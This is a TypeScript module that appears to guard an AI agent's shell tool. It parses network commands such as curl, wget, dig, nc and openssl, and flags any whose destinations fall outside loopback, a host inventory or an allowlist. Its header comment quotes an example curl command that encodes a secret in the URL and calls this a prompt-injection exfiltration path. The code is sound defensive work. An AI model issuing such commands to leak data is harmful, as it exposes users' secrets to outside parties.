import type { EgressPolicy } from '../config/types.js';
import { parseShell, type Word } from './shell.js';

/**
 * Read-only proof answers "can this command write on the host?" It does not
 * answer "can this command send data off the host?" A network client with a
 * literal destination, such as `curl -I https://example.com/c2VjcmV0`, is
 * otherwise auto-approved and is a prompt-injection exfiltration path.
 *
 * Egress policy upgrades a proven read-only command to `modifying` when any
 * destination is outside the host inventory, loopback, or the allowlist.
 */
export interface EgressOptions {
  policy: EgressPolicy;
  allowlist: readonly string[];
  /** Configured host names and addresses; a getter keeps later host edits visible. */
  inventory: readonly string[] | (() => readonly string[]);
}

const LOOPBACK_NAMES = new Set([
  'localhost',
  'localhost.localdomain',
  'ip6-localhost',
  'ip6-loopback',
  '0.0.0.0',
  '::',
  '::1',
  '0:0:0:0:0:0:0:1',
]);

/** Quick guard so most commands skip parsing twice. */
const NETWORK_COMMAND =
  /\b(?:curl|wget|dig|host|nslookup|ping|traceroute|tracepath|nc|pg_isready|getent|resolvectl|mysql|mariadb|psql|openssl)\b/;

const DIG_VALUE_OPTIONS = new Set(['-b', '-c', '-p', '-t', '-y']);
const HOST_VALUE_OPTIONS = new Set(['-c', '-N', '-R', '-t', '-W', '-m']);
const PING_VALUE_OPTIONS = new Set([
  '-c',
  '-i',
  '-w',
  '-W',
  '-s',
  '-t',
  '-I',
  '-Q',
  '-M',
  '-p',
  '-S',
  '-T',
  '-l',
]);
const TRACEROUTE_VALUE_OPTIONS = new Set([
  '-f',
  '-g',
  '-i',
  '-M',
  '-m',
  '-N',
  '-p',
  '-t',
  '-q',
  '-s',
  '-z',
  '-l',
  '-P',
]);
const TRACEPATH_VALUE_OPTIONS = new Set(['-l', '-p', '-m']);
// The read-only netcat allowlist only permits -z, -v, -n, -u, -w, -4, and -6.
// Of those, only -w consumes a value.
const NC_VALUE_OPTIONS = new Set(['-w']);

const NETWORK_DATABASES = new Set([
  'hosts',
  'ahosts',
  'ahostsv4',
  'ahostsv6',
  'networks',
  'protocols',
  'services',
  'netgroup',
]);

/** Lowercase, strip brackets, ports, IPv6 zones, and a trailing root dot. */
export function normalizeEgressHost(value: string): string {
  let host = value.trim().toLowerCase();
  host = host.replace(/^\[([^\]]+)\](?::\d+)?$/, '$1');
  host = host.replace(/^([^:]+):\d+$/, '$1');
  host = host.replace(/\.$/, '');
  host = host.replace(/%.*$/, '');
  return host;
}

export function isLoopbackHost(value: string): boolean {
  const host = normalizeEgressHost(value);
  return (
    LOOPBACK_NAMES.has(host) ||
    host.endsWith('.localhost') ||
    /^127\./.test(host) ||
    /^::ffff:127\./.test(host)
  );
}

function globToRegExp(pattern: string): RegExp {
  const escaped = pattern
    .replace(/[.+^${}()|[\]\\]/g, '\\$&')
    .replace(/\*/g, '.*')
    .replace(/\?/g, '.');
  return new RegExp(`^${escaped}$`, 'i');
}

function ipv4ToNumber(value: string): number | undefined {
  const parts = value.split('.');
  if (parts.length !== 4) return undefined;
  let number = 0;
  for (const part of parts) {
    if (!/^\d{1,3}$/.test(part)) return undefined;
    const octet = Number(part);
    if (octet > 255) return undefined;
    number = (number << 8) | octet;
  }
  return number >>> 0;
}

function cidrMatches(host: string, cidr: string): boolean {
  const [network, bitsText] = cidr.split('/');
  const bits = Number(bitsText);
  if (!network || !Number.isInteger(bits) || bits < 0 || bits > 32) return false;
  const address = ipv4ToNumber(host);
  const base = ipv4ToNumber(network);
  if (address === undefined || base === undefined) return false;
  const mask = bits === 0 ? 0 : (0xffffffff << (32 - bits)) >>> 0;
  return (address & mask) === (base & mask);
}

function matchesPattern(host: string, pattern: string): boolean {
  const normalized = normalizeEgressHost(pattern);
  if (!normalized) return false;
  if (normalized.includes('/')) return cidrMatches(host, normalized);
  return globToRegExp(normalized).test(host);
}

export function isAllowedEgress(host: string, options: EgressOptions): boolean {
  if (options.policy === 'any') return true;
  const normalized = normalizeEgressHost(host);
  if (!normalized) return true;
  if (isLoopbackHost(normalized)) return true;
  if (options.allowlist.some((pattern) => matchesPattern(normalized, pattern))) return true;
  if (options.policy === 'inventory') {
    const inventory =
      typeof options.inventory === 'function' ? options.inventory() : options.inventory;
    return inventory.some((pattern) => matchesPattern(normalized, pattern));
  }
  return false;
}

/** Hosts contacted by a command line. Only meaningful after `whyNotReadOnly`. */
export function egressDestinations(source: string): string[] {
  if (!NETWORK_COMMAND.test(source)) return [];
  let parsed;
  try {
    parsed = parseShell(source);
  } catch {
    return [];
  }
  const destinations: string[] = [];
  for (const command of parsed.commands) {
    const unwrapped = unwrap(command.words);
    if (!unwrapped) continue;
    destinations.push(...destinationsFor(unwrapped.name, unwrapped.args));
  }
  return [...new Set(destinations.map(normalizeEgressHost).filter(Boolean))];
}

export function findEgressViolation(source: string, options: EgressOptions): string | undefined {
  if (options.policy === 'any') return undefined;
  for (const destination of egressDestinations(source)) {
    if (!isAllowedEgress(destination, options)) return destination;
  }
  return undefined;
}

/** Rewrite known read-only wrappers to the command they eventually run. */
function unwrap(words: Word[]): { name: string; args: Word[] } | undefined {
  let index = 0;
  for (let guard = 0; guard < 8; guard++) {
    const name = bareCommand(words[index]?.text ?? '');
    if (!name) return undefined;
    if (name === 'sudo') {
      index++;
      if (words[index]?.text === '-n') index++;
      continue;
    }
    if (name === 'env') {
      index++;
      while (words[index]?.assignment) index++;
      continue;
    }
    if (name === 'command') {
      index++;
      if (words[index]?.text === '-v' || words[index]?.text === '-V') return undefined;
      continue;
    }
    if (name === 'timeout') {
      index++;
      while (words[index]?.text.startsWith('-')) {
        const option = words[index]!.text;
        if ((option === '-k' || option === '-s') && words[index + 1]) index += 2;
        else index++;
      }
      if (!words[index]) return undefined;
      index++;
      continue;
    }
    return { name, args: words.slice(index + 1) };
  }
  return undefined;
}

function bareCommand(name: string): string {
  return name.replace(/^\/(?:usr\/)?s?bin\//, '');
}

function destinationsFor(name: string, args: Word[], depth = 0): string[] {
  if (depth > 8) return [];
  const values = args.map((arg) => arg.text);
  const command = bareCommand(name);
  switch (command) {
    case 'curl':
      return curlDestinations(values);
    case 'wget':
      return wgetDestinations(values);
    case 'dig':
      return digDestinations(values);
    case 'find':
      return findDestinations(args, depth);
    case 'host':
      return firstOperands(values, HOST_VALUE_OPTIONS, 3);
    case 'nslookup':
      return firstOperands(values, new Set(), 3);
    case 'ping':
      return firstOperands(values, PING_VALUE_OPTIONS, 3);
    case 'traceroute':
      return firstOperands(values, TRACEROUTE_VALUE_OPTIONS, 3);
    case 'tracepath':
      return firstOperands(values, TRACEPATH_VALUE_OPTIONS, 3);
    case 'nc':
      return firstOperands(values, NC_VALUE_OPTIONS, 1);
    case 'pg_isready':
      return hostOptionDestinations(values);
    case 'mysql':
    case 'mariadb':
    case 'psql':
      return hostOptionDestinations(values);
    case 'openssl':
      return opensslDestinations(values);
    case 'getent':
      return getentDestinations(values);
    case 'resolvectl':
      return resolvectlDestinations(values);
    default:
      return [];
  }
}

/** Commands run by `find -exec` / `-execdir`, which the read-only check follows. */
function findDestinations(args: Word[], depth: number): string[] {
  const out: string[] = [];
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]!;
    if (arg.text !== '-exec' && arg.text !== '-execdir') continue;
    const end = args.findIndex(
      (entry, at) =>
        at > index && (entry.text === ';' || (entry.text === '+' && args[at - 1]?.text === '{}'))
    );
    if (end < 0) continue;
    const command = unwrap(args.slice(index + 1, end));
    if (command) out.push(...destinationsFor(command.name, command.args, depth + 1));
    index = end;
  }
  return out;
}

function firstOperands(args: string[], valueOptions: Set<string>, limit: number): string[] {
  const out: string[] = [];
  for (let index = 0; index < args.length && out.length < limit; index++) {
    const arg = args[index]!;
    if (arg === '--') continue;
    if (arg.startsWith('--')) {
      if (arg.includes('=')) continue;
      if (valueOptions.has(arg)) index++;
      continue;
    }
    if (arg.startsWith('-') && arg.length > 1) {
      const flag = arg.length === 2 ? arg : arg.slice(0, 2);
      if (arg.length === 2 && valueOptions.has(flag)) index++;
      continue;
    }
    out.push(arg);
  }
  return out;
}

function curlDestinations(args: string[]): string[] {
  const out: string[] = [];
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]!;
    if (arg === '--max-time' || arg === '--connect-timeout') {
      index++;
      continue;
    }
    if (arg.startsWith('--')) continue;
    if (arg.startsWith('-') && arg.length > 1) {
      const match = /^-([sSfkLvIi46]*)([mowH]?)$/.exec(arg);
      if (match?.[2]) index++;
      continue;
    }
    const host = urlHost(arg);
    if (host) out.push(host);
  }
  return out;
}

function wgetDestinations(args: string[]): string[] {
  const out: string[] = [];
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]!;
    if (arg === '-T' || arg === '-t') {
      index++;
      continue;
    }
    if (arg.startsWith('-')) continue;
    const host = urlHost(arg);
    if (host) out.push(host);
  }
  return out;
}

function digDestinations(args: string[]): string[] {
  const out: string[] = [];
  let nameSeen = false;
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]!;
    if (arg.startsWith('@')) {
      if (arg.length > 1) out.push(arg.slice(1));
      continue;
    }
    if (arg.startsWith('+')) continue;
    if (arg === '-x' || arg === '-q') {
      const value = args[++index];
      if (value !== undefined) out.push(value);
      nameSeen = true;
      continue;
    }
    if ((arg.startsWith('-x') || arg.startsWith('-q')) && arg.length > 2) {
      out.push(arg.slice(2));
      nameSeen = true;
      continue;
    }
    if (arg.startsWith('-')) {
      if (DIG_VALUE_OPTIONS.has(arg)) index++;
      continue;
    }
    // dig [@server] [name] [type] [class]: only the first operand is a destination.
    if (!nameSeen) {
      out.push(arg);
      nameSeen = true;
    }
  }
  return out;
}

function hostOptionDestinations(args: string[]): string[] {
  const out: string[] = [];
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]!;
    if (arg === '-h' || arg === '--host') {
      const value = args[++index];
      if (value && !value.startsWith('/')) out.push(value);
      continue;
    }
    if (arg.startsWith('--host=')) {
      const value = arg.slice('--host='.length);
      if (value && !value.startsWith('/')) out.push(value);
      continue;
    }
    if (arg.startsWith('-h') && arg.length > 2 && !arg.startsWith('--')) {
      const value = arg.slice(2);
      if (!value.startsWith('/')) out.push(value);
    }
  }
  return out;
}

function opensslDestinations(args: string[]): string[] {
  if (args[0] !== 's_client') return [];
  for (let index = 0; index < args.length; index++) {
    if (args[index] !== '-connect') continue;
    const value = args[index + 1];
    return value ? [value] : [];
  }
  return [];
}

function getentDestinations(args: string[]): string[] {
  let index = 0;
  while (index < args.length) {
    const arg = args[index]!;
    if (arg === '-s' || arg === '--service') {
      index += 2;
      continue;
    }
    if (arg.startsWith('-')) {
      index++;
      continue;
    }
    break;
  }
  const operands = args.slice(index).filter((arg) => !arg.startsWith('-'));
  const [database, ...keys] = operands;
  if (!database || !NETWORK_DATABASES.has(database)) return [];
  return keys;
}

function resolvectlDestinations(args: string[]): string[] {
  const query = args.indexOf('query');
  if (query < 0) return [];
  const out: string[] = [];
  for (let index = query + 1; index < args.length; index++) {
    const arg = args[index]!;
    if (
      arg === '--type' ||
      arg === '--class' ||
      arg === '--interface' ||
      arg === '--service' ||
      arg === '--protocol' ||
      arg === '-t' ||
      arg === '-c' ||
      arg === '-i' ||
      arg === '-s' ||
      arg === '-p'
    ) {
      index++;
      continue;
    }
    if (arg.startsWith('-')) continue;
    out.push(arg);
  }
  return out;
}

function urlHost(value: string): string | undefined {
  const text = value.trim();
  if (!text) return undefined;
  const withScheme = /^[a-z][a-z0-9+.-]*:\/\//i.test(text) ? text : `http://${text}`;
  try {
    return new URL(withScheme).hostname || undefined;
  } catch {
    const head = text.replace(/^[a-z][a-z0-9+.-]*:\/\//i, '').split(/[/?#]/)[0] ?? '';
    const withoutUser = head.includes('@') ? head.slice(head.lastIndexOf('@') + 1) : head;
    return withoutUser.replace(/:\d+$/, '') || undefined;
  }
}
